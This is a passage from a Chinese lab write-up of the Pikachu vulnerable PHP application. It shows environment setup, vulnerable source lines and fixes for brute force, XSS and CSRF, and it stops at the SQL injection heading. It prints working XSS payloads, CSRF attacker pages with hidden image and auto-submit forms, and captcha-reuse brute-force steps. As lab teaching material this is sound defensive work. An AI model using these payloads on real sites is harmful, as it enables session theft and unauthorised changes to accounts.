---
title: Pikachu 靶场通关实录：15 类漏洞 · 45 个用例 · 源码级成因与修复
date: 2026-11-27 10:40:00
slug: pikachu-45
tags:
  - 靶场通关
  - Web安全
  - SQL注入
  - XSS
  - 文件上传
  - SSRF
  - 源码审计
categories:
  - 渗透实验
---

<style>
/* 复现表里有很长的 payload 和文件路径，默认会顶出正文容器被裁掉。
   处理办法：第一列（用例号）不换行，其余单元格允许在任意字符处折行。
   这样表格始终收在正文宽度内，既不裁切也不需要横向滚动。 */
.article-entry table{max-width:100%}
.article-entry th:first-child,.article-entry td:first-child{white-space:nowrap}
.article-entry th:not(:first-child),.article-entry td:not(:first-child){overflow-wrap:anywhere}
</style>

> 一句话结论：**这 15 类漏洞，本质上是同一类错误的 15 种穿法——把「用户能控制的字符串」当成了「代码/路径/命令/身份」。**
>
> 本文不做 payload 大全，只做一件事：**每个用例都能指到具体那一行 PHP，说清它为什么错，然后给出能落地的修复代码。**
> 全部 45 个用例在我自己的机器上真实跑通，截图来自浏览器实际渲染，数据库/文件落地状态用 SQL 与文件系统二次核验，不是"看页面像成功了"。

<!-- more -->

**目录**

- [一、实验环境](#一、实验环境)
- [二、方法论：Source → Sink](#二、方法论：Source-→-Sink)
- [三、逐模块通关记录（15 类 · 45 用例）](#三、逐模块通关记录（15-类-·-45-用例）)
    - [暴力破解（Brute Force）· 4 个用例](#3-1-暴力破解（Brute-Force）·-4-个用例)
    - [XSS（跨站脚本）· 9 个用例](#3-2-XSS（跨站脚本）·-9-个用例)
    - [CSRF（跨站请求伪造）· 3 个用例](#3-3-CSRF（跨站请求伪造）·-3-个用例)
    - [SQL 注入 · 11 个用例](#3-4-SQL-注入-·-11-个用例)
    - [远程命令/代码执行（RCE）· 2 个用例](#3-5-远程命令-代码执行（RCE）·-2-个用例)
    - [文件包含 · 2 个用例](#3-6-文件包含-·-2-个用例)
    - [不安全的文件下载 · 2 个用例](#3-7-不安全的文件下载-·-2-个用例)
    - [不安全的文件上传 · 3 个用例](#3-8-不安全的文件上传-·-3-个用例)
    - [越权（Over Permission）· 2 个用例](#3-9-越权（Over-Permission）·-2-个用例)
    - [目录遍历 · 1 个用例](#3-10-目录遍历-·-1-个用例)
    - [敏感信息泄露 · 1 个用例](#3-11-敏感信息泄露-·-1-个用例)
    - [PHP 反序列化 · 1 个用例](#3-12-PHP-反序列化-·-1-个用例)
    - [XXE（XML 外部实体注入）· 1 个用例](#3-13-XXE（XML-外部实体注入）·-1-个用例)
    - [不安全的 URL 重定向 · 1 个用例](#3-14-不安全的-URL-重定向-·-1-个用例)
    - [SSRF（服务端请求伪造）· 2 个用例](#3-15-SSRF（服务端请求伪造）·-2-个用例)
- [四、结果总表](#四、结果总表)
- [五、修复优先级](#五、修复优先级)
- [六、踩坑清单](#六、踩坑清单)
- [七、附录](#七、附录)

---

## 一、实验环境

### 1.1 版本清单

| 项目 | 值 |
|---|---|
| 操作系统 | Windows（主机名 `LAPTOP-NHG103A6`，当前用户 `Lu`） |
| Web 服务器 | Apache 2.4.39（phpStudy 集成包，PHP 以 Fcgid 方式跑 php-cgi） |
| PHP | 5.6.9 nts |
| 数据库 | MySQL 5.7.26 |
| 站点根目录 | `D:\phpstudy_pro\WWW` |
| 靶场目录 | `D:\phpstudy_pro\WWW\pikachu-master` |
| 靶场入口 | `http://127.0.0.1/pikachu-master/` |
| 攻击者站点 | `http://127.0.0.1:8081`（`python -m http.server`，用于 CSRF 页面 / 远程包含 / webshell 回连验证） |
| 数据库账号 | `root` / `root`，业务库 `pikachu`，盲打库 `pkxss` |
| 浏览器 | Edge（自动化驱动：Playwright `channel="msedge"`，headless） |
| 内置账号 | `admin/123456`（level 1）、`pikachu/000000`（level 2）、`test/abc123`（level 3） |
| member 表 | 7 条记录（vince / allen / kobe / grady / kevin / lucy / lili），口令列统一 `md5('123456')` |

**第一个坑先记下来**：靶场目录叫 `pikachu-master`，不是 `pikachu`。GitHub 下载的 ZIP 解压后自带 `-master` 后缀，直接访问 `/pikachu/` 会吃 404——这个坑能劝退一半第一次搭的人。

![Pikachu 首页](/images/pikachu-45/00-home.png?v=2)

### 1.2 为了通关做的环境改动

环境不是"装好就能打"。下面 8 项改动，每一项都对应后面某个用例能否跑通的硬前提，**不改就是打不出来，不是姿势问题**：

| 改动项 | 改动前 | 改动后 | 为什么必须改 |
|---|---|---|---|
| `php.ini` 的 `allow_url_include` | `Off`（第 825 行） | `On` | `fi02` 远程文件包含要真的 `include "http://..."`；关着的话 PHP 直接拒绝，用例做不出来 |
| `php.ini` 的 `upload_tmp_dir` | 空（未设置） | `"D:/phpstudy_pro/Extensions/tmp"` | 不设置时 `$_FILES[...]['error']` 直接是 `UPLOAD_ERR_NO_TMP_DIR`，三个上传用例全挂 |
| `pkxss` 库 | 未初始化 | 执行 `pkxss/pkxss_install.php`，建成 `cookies/fish/keypress/users` 四张表 | `xss09` 盲打要有人"中招"后往这个库里写数据 |
| `C:\pika_secret.txt` | 不存在 | 内容 `PIKA-FILEREAD-MARKER`（20 字节） | `dl01` 要证明能穿越到**站点根之外**，需要一个只有本机才有的标记文件 |
| `message` 表 | 靶场自带若干条 | 固定 3 条基线留言 | `xss03`（存储型）与 `sqli11`（删除注入）需要可复现的固定基线：3 条 → 0 条 |
| `httpinfo` 表 | 可能有历史数据 | 清空 | `sqli09` 的 HTTP 头注入会往这里写记录 |
| `users` 表 | 可能被 `op2` 插过 `hackerNN` | 只保留 3 个内置账号 | 垂直越权测试要能反复复现"level=2 建出 level=1 账号" |
| `attacker/` 目录 | 无 | 8 个载荷文件 | 造一个真实的"攻击者站点"：CSRF 自动提交页、远程包含用 txt、webshell、图片马 |

改动前先备份：`php.ini` → `php.ini.bak-pikalab`。

### 1.3 三条启动命令

phpStudy 的图形面板不会帮你把服务拉起来（至少我这台机器上是），所以直接命令行起：

```bash
# 1) MySQL
cd /d/phpstudy_pro/Extensions/MySQL5.7.26
./mysqld.exe --defaults-file="D:/phpstudy_pro/Extensions/MySQL5.7.26/my.ini" &

# 2) Apache（注意 -f 指向 httpd.conf）
cd /d/phpstudy_pro/Extensions/Apache2.4.39/bin
./httpd.exe -f "D:/phpstudy_pro/Extensions/Apache2.4.39/conf/httpd.conf" &

# 3) 攻击者站点（后面 CSRF / 远程包含 / webshell 验证都要它）
cd pikachu-lab/attacker && python -m http.server 8081 --bind 127.0.0.1 &
```

重启 Apache 时注意：`httpd -k restart` **不生效**，会报 `AH00436: No installed service named "Apache2.4"`——因为 Apache 不是以 Windows 服务方式安装的。正确做法是先 `taskkill /F /IM httpd.exe` 再重新起。

### 1.4 靶场结构速览

```
pikachu-master/
├── inc/
│   ├── config.inc.php        # 数据库连接（root/root）
│   └── uploadfunction.php    # 三个上传模块共用的校验函数（本文的重点反面教材）
├── pkxss/                    # XSS 盲打后台（要单独初始化库）
└── vul/
    ├── burteforce/  csrf/  dir/  fileinclude/  infoleak/
    ├── overpermission/  rce/  sqli/  ssrf/  unsafedownload/
    ├── unsafeupload/  unserilization/  urlredirect/  xss/  xxe/
```

15 个目录 = 15 类漏洞，下面按"攻击面从低到高"的顺序一个个过。

---

## 二、方法论：Source → Sink

打靶场最怕的是背 payload。背下来的东西换个函数就失效了。真正可迁移的思路只有一个：

**找到 Source（用户能控制的数据），追踪它到 Sink（危险函数），看中间有没有在正确的语义层上做过滤。**

| 漏洞类型 | Source | Sink（危险汇聚点） |
|---|---|---|
| SQL 注入 | `$_GET / $_POST / $_COOKIE / HTTP 头` | 字符串拼接 → `mysqli_query()` |
| XSS | 同上 | `echo` / `{$var}` 插值 / `innerHTML` |
| 命令执行 | 表单字段 | `shell_exec()` / `system()` / `eval()` |
| 文件包含 | `filename` 参数 | `include / require` |
| 任意文件下载 | `filename` 参数 | `fopen()` / `readfile()` |
| 文件上传 | `$_FILES` | `move_uploaded_file()` 到可执行目录 |
| 越权 | `username` / 隐藏的 role 字段 | 只查登录态、不查归属/角色的 SQL |
| SSRF | `url` 参数 | `curl_exec()` / `file_get_contents()` |
| XXE | XML 报文 | `simplexml_load_string(..., LIBXML_NOENT)` |
| 反序列化 | `o` 参数 | `unserialize()` |
| 开放重定向 | `url` 参数 | `header("Location: ...")` |

**四问定位法**（每个用例我都走一遍）：

1. **谁能控制这个值？** 匿名用户？登录用户？只有管理员？
2. **它最后进了哪个函数？** 不是"哪个页面"，是哪个函数。
3. **中间过滤了吗？过滤在哪个语义层？** 这一步是分水岭：
   - 在 SQL **语法层**过滤（`escape()`）= 有效（但仍有宽字节这类编码层绕过）；
   - 在 HTML **标签层**过滤（`preg_replace` 删 `<script>`）= 无效，因为浏览器认的是**标签语义**，不是字符串长相；
   - 在**前端**过滤（JS 校验）= 完全无效，攻击者根本不走浏览器。
4. **有没有第二处消费？** 同一个参数被用两次（比如 `sqli_search.php` 既拼 SQL 又回显 HTML），就得防两次。

### 2.1 证据规范：三处一致才算"打通"

页面弹个窗不等于漏洞成立。每个用例我都要求下面三处能互相印证，缺一个就当没打通：

| 验证层次 | 手段 | 举例 |
|---|---|---|
| ① 页面表现 | 浏览器截图（含真实弹窗/回显） | XSS 弹窗、`login success` 回显 |
| ② 服务端状态 | 直接查 MySQL | CSRF 改完 `member` 表字段真的变了；`op2` 的 `hackerNN` 真的入库了 |
| ③ 落地物 | 文件系统 / 二次访问 | `uploads/shell.php` 真的在，访问它回显 `UPLOAD-RCE-OK:Lu` |

比如 `up03`（图片马）如果只看上传页提示"上传成功"，那什么都没证明——真正的证据是：文件落在 `uploads/2026/11/26/xxx.jpg`，然后用 `fi_local.php` 把它当 PHP 包含，回显出 `IMG-SHELL-OK`。**能执行才叫 getshell，能上传只叫能传文件。**

> 关于截图的说明：文中截图都取自真实浏览器页面，没有压任何水印或请求标注。原生 `alert()` 是浏览器 UI，不会进入网页截图；为了保留"弹窗确实弹了"这个证据，脚本把浏览器真实捕获到的弹窗文本，按 Chromium 弹窗的样式还原到页面截图里（只影响这一处展示，页面业务内容未改）。下载类接口浏览器会直接触发下载、页面留白，这两张把响应正文单独呈现。这一点在[附录 B](#附录-B：证据是怎么采的，为什么可信)里有完整交代。

---

## 三、逐模块通关记录（15 类 · 45 用例）

每个模块固定五段：**风险画像 → 源码缺陷（文件:行号）→ 复现表 → 截图 → 成因与修复**。

---

### 3.1 暴力破解（Brute Force）· 4 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 无速率限制的登录接口，可被字典自动化枚举 |
| CWE | CWE-307（对过量认证尝试缺乏限制）、CWE-521（弱口令策略） |
| 严重度 | 高（拿到账号即拿到全部数据面） |
| 前置 | 无，匿名可打 |

#### 源码缺陷

四个子页面是"同一个漏洞的四种防护写法"，从裸奔到有防护：

```php
// vul/burteforce/bf_form.php:23-38 —— 裸奔：无验证码、无锁定、无延迟
//典型的问题,没有验证码,没有其他控制措施,可以暴力破解        ← 作者原话
if(isset($_POST['submit']) && $_POST['username'] && $_POST['password']){
    $username = $_POST['username'];
    $password = $_POST['password'];
    $sql = "select * from users where username=? and password=md5(?)";  // 这句反而是安全的（预处理）
    $line_pre = $link->prepare($sql);
    $line_pre->bind_param('ss',$username,$password);
    ...
    $html.= '<p> login success</p>';
}
```

注意这里有个容易写错的地方：`bf_form.php` 的 SQL **用了预处理**，它的问题不在注入，
而在于"除了比对口令之外什么都没做"——没有验证码、没有失败计数、没有延迟、没有锁定。
所以这一关考的是"认证尝试的速率"，不是"语句拼接"。

```php
// vul/burteforce/bf_client.php:84 —— 验证码"只活在前端"
<form id="bf_client" ... onsubmit="return validate()">
```

```javascript
// bf_client.php:134-149 —— 验证码由 JS 现场生成，写进 DOM（:147 checkCode.value = code）
function createCode() {
    code = "";
    for (var i = 0; i < 5; i++) { code += selectChar[Math.floor(Math.random()*36)]; }
    if (checkCode) { checkCode.className = "code"; checkCode.value = code; }
}
// bf_client.php:151-169 —— 比对也在前端：拿输入框的值和全局变量 code 比
function validate() {
    var inputCode = document.querySelector('#bf_client .vcode').value;
    if (inputCode != code) { alert("验证码输入错误！"); createCode(); return false; }
    return true;
}
```

关键在服务端那一侧：`bf_client.php:22` 起的 PHP 只读 `$_POST['username']` 和 `$_POST['password']`，
**从头到尾没有读过 `$_POST['vcode']`**（全文件搜 `vcode` 只有第 105 行的输入框和第 152 行的 JS，服务端一次都没取）。
也就是说这枚验证码连"发到后端"这一步都没有，它是纯装饰。

```php
// inc/showvcode.php:7 —— 验证码明文写进 Cookie 发给前端
$_SESSION['vcode']=vcodex();
//验证码绕过 on server 这里其实还是有一个问题,就是服务端将验证码字符串以明文COOKIE的方式给了前端,那验证码还有什么鸟意义。。。
setcookie('bf[vcode]',$_SESSION['vcode']);
```

这一段连注释都是作者自己写的。也就是说这一关的验证码**既不用 OCR，也不会过期**：
爆破脚本只要请求一次 `/inc/showvcode.php`，从 `Set-Cookie` 里读走 `bf[vcode]`，就能一直用这一枚往下撞。

```php
// vul/burteforce/bf_server.php:36-38 —— 验证码在服务端比对，但比对后不销毁
if (strtolower($_POST['vcode']) != strtolower($_SESSION['vcode'])) {
    $html.="<p>验证码错误</p>";
    //应该在验证完成后,销毁该$_SESSION['vcode']   ← 作者自己写了这句注释，但没写代码
}
```

```php
// vul/burteforce/bf_token.php:36-63 —— token 每次请求都换，防的是"重放"不是"爆破"
if($token == $_SESSION['token']){ ... }
set_token();   // 第 63 行：页尾重新发一枚新 token
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| bf01 | `POST /vul/burteforce/bf_form.php` | `username=admin&password=123456&submit=Login` | 回显 `login success` |
| bf02 | `POST /vul/burteforce/bf_client.php`（不带 `vcode`，也不点提交按钮） | 连续 20 次 `wrong0000`~`wrong0019`，第 21 次 `123456` | 20 次失败**无任何锁定**；第 21 次 `login success`——服务端从来不校验验证码 |
| bf03 | `GET /inc/showvcode.php` 取一次票 → `POST /vul/burteforce/bf_server.php` | 从 `Set-Cookie: bf[vcode]=XXXX` 读走明文验证码，同一枚连用 2 次 | 第 1 次通过、**第 2 次仍通过**（不销毁 = 无限复用，且无需 OCR） |
| bf04 | `POST /vul/burteforce/bf_token.php` | 3 次错误口令，第 4 次正确 | 3 次均"被拒"但无锁定；第 4 次 `login success` |

![bf01 纯表单爆破](/images/pikachu-45/bf01-form.png?v=2)

![bf02 前端校验绕过 + 无锁定](/images/pikachu-45/bf02-client.png?v=2)

![bf03 验证码可无限复用](/images/pikachu-45/bf03-vcode.png?v=2)

![bf04 token 现取现用](/images/pikachu-45/bf04-token.png?v=2)

#### 成因

三层防护全部用错了位置：

1. **前端校验（bf02）不是防护，是 UX。** 这一关的验证码由 JS 的 `createCode()` 现场生成、由 JS 的 `validate()` 现场比对，PHP 侧压根没读 `$_POST['vcode']`。所以连"绕过"都谈不上——我用 `requests` 直接发一个只有 `username/password/submit` 的 POST，验证码从来没进入过这个请求。**校验跑在攻击者机器上的那一刻，它就不再是校验了。**
2. **验证码不销毁（bf03）等于没有验证码。** 而且这一关有两层问题叠在一起：验证码明文躺在 Cookie `bf[vcode]` 里（`showvcode.php:7`），爆破工具连图都不用识别；`$_SESSION['vcode']` 用完又不 `unset()`，同一枚就能配同一个口令无限次重试。两层叠加的结果是——爆破成本和完全没有验证码一样，只多了一个 HTTP 请求。
3. **token（bf04）防的是 CSRF，不是爆破。** 每次请求都换新 token，攻击者只要"取一次票投一次票"，节奏完全不受影响。token 与"失败次数限制"是两种不同机制，不能互相替代。
4. **真正缺的东西一个都没有**：失败计数与锁定、递增延迟、IP/账号维度限流、登录失败告警。

#### 修复

```php
// 修复前（bf_server.php）：验证码比对后不销毁
if (strtolower($_POST['vcode']) != strtolower($_SESSION['vcode'])) {
    $html.="<p>验证码错误</p>";
}
```

```php
// 修复后：比对即销毁 + 失败计数 + 递增延迟
session_start();
$key = 'bf_fail_' . md5($_SERVER['REMOTE_ADDR'] . $_POST['username']);
$fail = $_SESSION[$key] ?? 0;

// 1) 验证码：取出即销毁，一次一验
$code = $_SESSION['vcode'] ?? '';
unset($_SESSION['vcode']);
if (!$code || strtolower($_POST['vcode']) !== strtolower($code)) {
    exit('验证码错误或已失效');           // 这次失败也要计数
}

// 2) 失败锁定：同一 IP+账号 5 次失败锁 15 分钟
if ($fail >= 5) {
    exit('尝试次数过多，请 15 分钟后再试');
}

// 3) 口令校验用预处理，别拼字符串
$stmt = $link->prepare("select id,username from users where username=? and password=md5(?)");
$stmt->bind_param('ss', $_POST['username'], $_POST['password']);
$stmt->execute();

if ($stmt->get_result()->num_rows === 1) {
    $_SESSION[$key] = 0;                  // 成功清零
    $_SESSION['user'] = $_POST['username'];
} else {
    $_SESSION[$key] = $fail + 1;          // 失败累加
    sleep(min(2 ** $fail, 8));            // 递增延迟，抬高爆破成本
    echo '登录失败';
}
```

> 一句话：**能挡住自动化脚本的从来不是"多一步交互"，而是"每次失败都有代价"。**

还有一个容易漏的点：`inc/showvcode.php:7` 那句 `setcookie('bf[vcode]', $_SESSION['vcode'])` 必须删掉。
验证码的唯一容身之处是服务端会话，前端只应该拿到"图片"。一旦把明文塞进 Cookie，
不管画得多花，攻击者读一下 `Set-Cookie` 就完事了。

---

### 3.2 XSS（跨站脚本）· 9 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 攻击者在受害者浏览器里以站点身份执行 JS：窃取 Cookie / 会话、伪造请求、钓鱼、蠕虫传播 |
| CWE | CWE-79（跨站脚本） |
| 严重度 | 高（存储型可打到管理员 → 直接变 RCE 的跳板） |
| 前置 | 反射型/DOM 型：构造链接即可；`xss02` 需登录；`xss09` 需管理员访问后台 |

#### 源码缺陷

**① 反射型（GET）—— 输入直接插进 HTML 字符串**

```php
// vul/xss/xss_reflected_get.php:24-27
if($_GET['message']=='kobe'){
    $html.="<p class='notice'>愿你和{$_GET['message']}一样，永远年轻，永远热血沸腾！</p>...";
}else{
    $html.="<p class='notice'>who is {$_GET['message']},i don't care!</p>";   // 原样插值
}
```

**② 反射型（POST）—— 同一个错误，换个方法**

```php
// vul/xss/xsspost/xss_reflected_post.php:44-47
$html.="<p class='notice'>who is {$_POST['message']},i don't care!</p>";
```

**③ 存储型 —— 入库只 escape，出库不过滤**

```php
// vul/xss/xss_stored.php:24-25  写入
$message=escape($link, $_POST['message']);          // 只做了 SQL 转义，HTML 层面什么都没做
$query="insert into message(content,time) values('$message',now())";
// ...:36  顺带的删除注入（is_numeric 判断在这行被绕开）
$query="delete from message where id={$_GET['id']}";
```

**④ DOM 型 —— 漏洞在浏览器端，PHP 完全无辜**

```javascript
// vul/xss/xss_dom.php:49-50
var str = document.getElementById("text").value;
document.getElementById("dom").innerHTML = "<a href='"+str+"'>what do you see?</a>";
// 作者贴心地在 :51-52 留了答案：
//试试：'><img src="#" onmouseover="alert('xss')">
```

**⑤ 四种"过滤"的四种死法**

```php
// xss_01.php:21  黑名单：只删 <script>
$message=preg_replace('/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/', '', $_GET['message']);
// xss_02.php:26  htmlspecialchars 缺 ENT_QUOTES（单引号不转义）
$message=htmlspecialchars($_GET['message']);
$html2.="<a href='{$message}'>{$message}</a>";     // :30  单引号能逃出属性
// xss_03.php:29  ENT_QUOTES 齐了，但 href 允许 javascript: 伪协议
$message=htmlspecialchars($_GET['message'],ENT_QUOTES);
$html.="<a href='{$message}'> 阁下自己输入的url还请自己点一下吧</a>";   // :30
// xss_04.php:33 + :81  变量直出到 <script> 里的字符串字面量
$jsvar=$_GET['message'];
...  <script>  $ms='<?php echo $jsvar;?>';  </script>
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| xss01 | `GET /vul/xss/xss_reflected_get.php?message=<script>alert(document.domain)</script>&submit=submit` | 经典 `<script>` | 弹窗内容 `127.0.0.1`（证明跨域点可控） |
| xss02 | 先 `POST xsspost/post_login.php`（admin/123456），再 `POST xss_reflected_post.php` | `<script>alert('post-xss')</script>` | 弹窗 `post-xss` |
| xss03 | `POST xss_stored.php`，随后刷新页面两次 | `<script>alert('stored-1')</script>` | 两次访问仍触发，共 3 次弹窗（**持久化**，不是回显） |
| xss04 | `GET xss_dom.php` → 输入框填 → 点按钮 | `'><img src=x onerror=alert('dom-xss')>` | 弹窗 `dom-xss`（数据没过服务端） |
| xss05 | `GET xss_01.php?message=<img src=x onerror=alert('xss01')>` | 不含 `script` | 弹窗 `xss01`：黑名单只删 `<script>`，`onerror` 完好 |
| xss06 | `GET xss_02.php?message=' onmouseover='alert(1)` | 单引号闭合属性 | 鼠标悬停链接弹出 `1` |
| xss07 | `GET xss_03.php?message=javascript:alert('xss03')` | 伪协议 | 点击链接弹出 `xss03`（`ENT_QUOTES` 挡不住协议头） |
| xss08 | `GET xss_04.php?message=';alert('xss04');//` | 闭合 JS 字符串 | 弹窗 `xss04` |
| xss09 | `POST xss_blind.php`（意见反馈）→ 管理员登录 `xssblind/admin.php` | `<script>alert('blind-xss')</script>` | 管理员一开后台就弹窗（**盲打**，攻击者看不到执行现场） |

![xss01 反射型 GET](/images/pikachu-45/xss01-get.png?v=2)

![xss02 反射型 POST](/images/pikachu-45/xss02-post.png?v=2)

![xss03 存储型：入库后刷新两次仍触发](/images/pikachu-45/xss03-stored.png?v=2)

![xss04 DOM 型](/images/pikachu-45/xss04-dom.png?v=2)

![xss05 绕过黑名单：只删 script](/images/pikachu-45/xss05-01.png?v=2)

![xss06 绕过 htmlspecialchars 缺 ENT_QUOTES](/images/pikachu-45/xss06-02.png?v=2)

![xss07 绕过 ENT_QUOTES：javascript 伪协议](/images/pikachu-45/xss07-03.png?v=2)

![xss08 变量直出 script](/images/pikachu-45/xss08-04.png?v=2)

![xss09 盲打 XSS](/images/pikachu-45/xss09-blind.png?v=2)

#### 成因

- **XSS 的本质是"数据进入了解析器"**：PHP 把 `$_GET['message']` 当成 HTML **源码**输出，浏览器也把它当 HTML **源码**解析——两边对同一串字节的理解不一致，就是 XSS 的土壤。
- **四种过滤，四种错法**（这是本模块最值得抄进笔记的部分）：

| 过滤手法 | 为什么错 | 正确做法 |
|---|---|---|
| `preg_replace` 删 `<script>` | 浏览器可用 `<img onerror>`、`<svg onload>`、`<body onload>`… 攻击面是**标签的集合**，不是某个标签 | 不靠黑名单，靠**输出编码** |
| `htmlspecialchars($s)` 不带参数 | 默认 `ENT_COMPAT` 只转双引号，**单引号原样保留** → 属性用单引号包裹时直接逃逸 | `htmlspecialchars($s, ENT_QUOTES, 'UTF-8')` |
| `ENT_QUOTES` 齐了 | 属性值虽然安全，但 `href="javascript:..."` 里**协议本身**就是代码 | 还要校验协议白名单（只允许 `http/https`）或强制加前缀 |
| 直接塞进 `<script>` | HTML 编码对 JS 上下文无效，`'` 就是 `'` | 用 `json_encode($s, JSON_HEX_TAG\|JSON_HEX_AMP\|JSON_HEX_APOS\|JSON_HEX_QUOT)` |
| （DOM 型）前端 `innerHTML` | 服务端全程没参与，后端过滤再狠也没用 | 用 `textContent` 而非 `innerHTML`；必须渲染 HTML 时走 DOMPurify |

- **存储型（xss03）的成因是"入库存的是转义后的字符串"**：`escape()` 是给 SQL 用的，它不解决"这段文本将来在哪个上下文里被渲染"。入库的应该是**原始数据**，输出时按上下文编码——Pikachu 把这个顺序做反了，所以列表页每刷新一次就执行一次，XSS 就从"一次性"变成了"持久化的"。

#### 修复

```php
// 修复前（xss_reflected_get.php）
$html.="<p class='notice'>who is {$_GET['message']},i don't care!</p>";
```

```php
// 修复后：按输出上下文编码（HTML 文本上下文）
function h($s) { return htmlspecialchars($s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8'); }
$html .= "<p class='notice'>who is " . h($_GET['message']) . ",i don't care!</p>";
```

```php
// 修复后：href 属性 —— 编码之后还要验协议
$url = h($_GET['message']);
if (!preg_match('#^https?://#i', trim($_GET['message']))) {
    $url = '#';                       // 非 http(s) 一律降级
}
$html .= "<a href=\"{$url}\" rel=\"noopener noreferrer\">点我</a>";
```

```javascript
// 修复后：DOM 型 —— 用 textContent，不拼 HTML
document.getElementById("dom").textContent = str;
// 如果确实需要富文本：DOMPurify.sanitize(str, {ALLOWED_TAGS:['b','i','u']})
```

```php
// 修复后：存储型 —— 入库存原样，出库再编码
$stmt = $link->prepare("insert into message(content,time) values(?,now())");  // 预处理解决 SQL 注入
$stmt->bind_param('s', $_POST['message']);                                    // 不提前 escape
$stmt->execute();
// 渲染时：
echo "<p>" . h($row['content']) . "</p>";
```

**再加一道兜底：CSP。** 即使某处漏了编码，`Content-Security-Policy: default-src 'self'; script-src 'self'` 也能让内联 `<script>` 直接不执行——纵深防御的最后一张网。

---

### 3.3 CSRF（跨站请求伪造）· 3 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 攻击者不需要偷 Cookie，只让受害者的浏览器"顺手"发一个带 Cookie 的请求，就能替受害者改数据 |
| CWE | CWE-352（跨站请求伪造） |
| 严重度 | 中高（取决于被伪造成什么操作：改邮箱→找回密码→账号接管） |
| 前置 | 受害者已登录靶场，且访问了攻击者页面 |

#### 源码缺陷

```php
// vul/csrf/csrfget/csrf_get_edit.php:33  —— GET 请求直接改数据，全凭 $_SESSION 认人
$query="update member set sex='{$getdata['sex']}',phonenum='{$getdata['phonenum']}',
        address='{$getdata['add']}',email='{$getdata['email']}'
        where username='{$_SESSION['csrf']['username']}'";     // 身份只看会话，不看请求来源
```

```php
// vul/csrf/csrftoken/token_get_edit.php:33  —— 加了 token，但比较用的是 ==
if($_GET['sex']!=null && $_GET['phonenum']!=null && $_GET['add']!=null && $_GET['email']!=null
   && $_GET['token']==$_SESSION['token']){
```

#### 复现

攻击者侧页面放在 `http://127.0.0.1:8081`（独立源，模拟第三方站点）：

```html
<!-- attacker/csrf_get.html —— GET 型：一个 <img> 就够了 -->
<img src="http://127.0.0.1/pikachu-master/vul/csrf/csrfget/csrf_get_edit.php
          ?sex=girl&phonenum=99999999999&add=GET-CSRF&email=csrf@evil.com&submit=submit"
     style="display:none">
```

```html
<!-- attacker/csrf_post.html —— POST 型：自动提交的隐藏表单 -->
<form action="http://127.0.0.1/pikachu-master/vul/csrf/csrfpost/csrf_post_edit.php" method="POST">
  <input name="sex" value="boy"><input name="phonenum" value="88888888888">
  <input name="add" value="POST-CSRF"><input name="email" value="hacker@evil.com">
  <input type="submit" name="submit" value="submit">
</form>
<body onload="(function(){HTMLFormElement.prototype.submit.call(document.forms[0]);})()">
```

| # | 步骤 | 结果（直接查库） |
|---|---|---|
| csrf01 | 受害者 `vince/123456` 登录 → 打开攻击者 `csrf_get.html` | `member.vince`：`boy / 18626545453 / chain / vince@pikachu.com` → **`girl / 99999999999 / GET-CSRF / csrf@evil.com`** |
| csrf02 | 同上，打开 `csrf_post.html` | → **`boy / 88888888888 / POST-CSRF / hacker@evil.com`** |
| csrf03 | 三步实证：①会话里从未生成过 token 时，不带 token 直接提交；②token 已存在时，不带 token 提交；③带正确 token 提交 | ①**成功**（`null == null` 为真，地址被改成 `NULL-TOKEN`）；②被拦，未生效；③成功（改成 `WITH-TOKEN`） |

![csrf01 GET 型](/images/pikachu-45/csrf01-get.png?v=2)

![csrf02 POST 型](/images/pikachu-45/csrf02-post.png?v=2)

![csrf03 token：null==null 直通](/images/pikachu-45/csrf03-token.png?v=2)

#### 成因

1. **GET 型（csrf01）**：`csrf_get_edit.php` 把"改资料"这种**写操作**放在了 GET 上。只要构造一个 `<img src>`，浏览器加载图片就会带上靶场的 Cookie 发请求——页面连"点击"都不需要。
2. **POST 型（csrf02）**：改成 POST 也只是抬高了门槛（需要一个自动提交的表单），**没有任何防护作用**。POST 不等于 CSRF 安全。
3. **token 型（csrf03）有两个真问题**：
   - **用 `==` 比较**：PHP 里 `null == null` 为真。如果会话里还没生成过 token（`$_SESSION['token']` 为 null），而请求里也不带 token（`$_GET['token']` 为 null），这个判断**直接通过**。所以"第一次访问"这个窗口是完全不设防的。必须用 `hash_equals()` 做严格比较。
   - **token 放在 GET 的 URL 里**：会进浏览器历史、Referer、服务器日志，泄漏面大。token 应该走 POST 体或自定义头。
4. **根源在认证模型**：服务端只用 Cookie 认人，无法区分"受害者自愿发的"和"攻击者页面诱导发的"。防御的关键是引入**攻击者无法预测、也无法跨源读取**的一个额外凭据（CSRF token）或**来源校验**（`Origin`/`Referer` 白名单）或 **SameSite Cookie**。

#### 修复

```php
// 修复前（token_get_edit.php:33）
if(... && $_GET['token']==$_SESSION['token']){   // null==null 直接过；== 还会做类型转换
```

```php
// 修复后：严格比较 + token 走 POST + 一次性
session_start();
if ($_SERVER['REQUEST_METHOD'] !== 'POST') { http_response_code(405); exit; }   // 写操作只允许 POST

$token = $_POST['token'] ?? '';
if (empty($_SESSION['csrf_token']) || !hash_equals($_SESSION['csrf_token'], $token)) {
    http_response_code(403); exit('CSRF token 校验失败');
}
unset($_SESSION['csrf_token']);      // 一次一用，防重放
```

```php
// 修复后：再叠一层来源校验 + Cookie 属性
$origin = $_SERVER['HTTP_ORIGIN'] ?? '';
if ($origin && !in_array($origin, ['http://127.0.0.1'], true)) {
    http_response_code(403); exit('非法来源');
}
session_set_cookie_params([
    'httponly' => true,
    'samesite' => 'Lax',      // 跨站 POST 不带 Cookie，直接掐死大部分 CSRF
    'secure'   => false,      // 生产环境 HTTPS 下置 true
]);
```

> 三道防线各自独立：**SameSite 挡掉跨站携带 → Origin 校验挡掉伪造来源 → CSRF token 挡掉"凭据被借用"**。任意一道失效，剩下两道还在。

---
### 3.4 SQL 注入 · 11 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 绕过认证、拖库、改删数据；配合 `load_file`/`into outfile` 可升级为文件读写乃至 RCE |
| CWE | CWE-89（SQL 注入） |
| 严重度 | 严重（Pikachu 里 11 个变体，是所有模块里最厚的一块） |
| 前置 | 大部分无需登录；`sqli09` 需登录 |

#### 源码缺陷

